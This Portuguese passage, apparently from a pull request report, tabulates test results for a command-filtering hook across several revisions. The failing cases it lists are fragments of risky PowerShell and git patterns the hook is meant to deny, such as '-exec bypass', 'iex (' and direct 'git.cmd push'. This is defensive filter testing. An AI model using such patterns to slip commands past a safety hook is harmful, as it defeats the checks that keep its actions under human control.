| `main` | 555 | 17 | os 13 de antes, o `$bmp.Save` com `git.png` e os 3 `git.cmd`/`GIT.BAT push` diretos, que a `main` também deixa passar |
| segunda revisão (`cad5b47`) | 561 | 11 | as 8 listas com vírgula no fim do bloqueio e os 3 `git.cmd`/`GIT.BAT push` |
| terceira revisão (`47f34d7`) | 572 | 0 | |

Depois da quarta revisão (579 casos):

| Hook conferido | Passam | Falham | O que falha |
|---|---|---|---|
| `main` | 561 | 18 | os 17 de antes e o `Start("notepad", ("x.txt"))`, que a `main` nega (diferença aceita) |
| terceira revisão (`47f34d7`) | 573 | 6 | as 6 listas com variável ou interpretador |
| quarta revisão (`3ba4935`) | 579 | 0 | |

Depois da quinta revisão (586 casos):

| Hook conferido | Passam | Falham | O que falha |
|---|---|---|---|
| `main` | 571 | 15 | as 4 opções abreviadas, o heredoc com `-exec bypass`, as 2 listas sem espaço (R1 e `iex`), as 3 listas completas com `& @(`, `& $(` (pergunta) e `iex (`, os 3 `git.cmd`/`GIT.BAT push` e o `-wd`/`-workingdirectory`: tudo o que a branch nega ou libera a mais de propósito |
| quarta revisão (`3ba4935`) | 576 | 10 | os 6 que dependiam da vírgula no fim (agora negados) e os 4 `Start` com `$` no meio |
| quinta revisão (`c460855`) | 586 | 0 | |

Depois da sexta revisão (590 casos):

| Hook conferido | Passam | Falham | O que falha |
|---|---|---|---|
| `main` | 578 | 12 | as 4 opções abreviadas, o heredoc com `-exec bypass`, as 2 listas sem espaço (R1 e `iex`), as 3 listas completas com `& @(`, `& $(` (pergunta) e `iex (` e o `-wd`/`-workingdirectory`: tudo o que a branch nega ou libera a mais de propósito |
| quinta revisão (`c460855`) | 583 | 7 | os 7 casos novos com `.cmd`/`.bat` (a chave, o `more.cmd` e o `cd.cmd`/`pushd.bat`) |
| esta branch | 590 | 0 | |
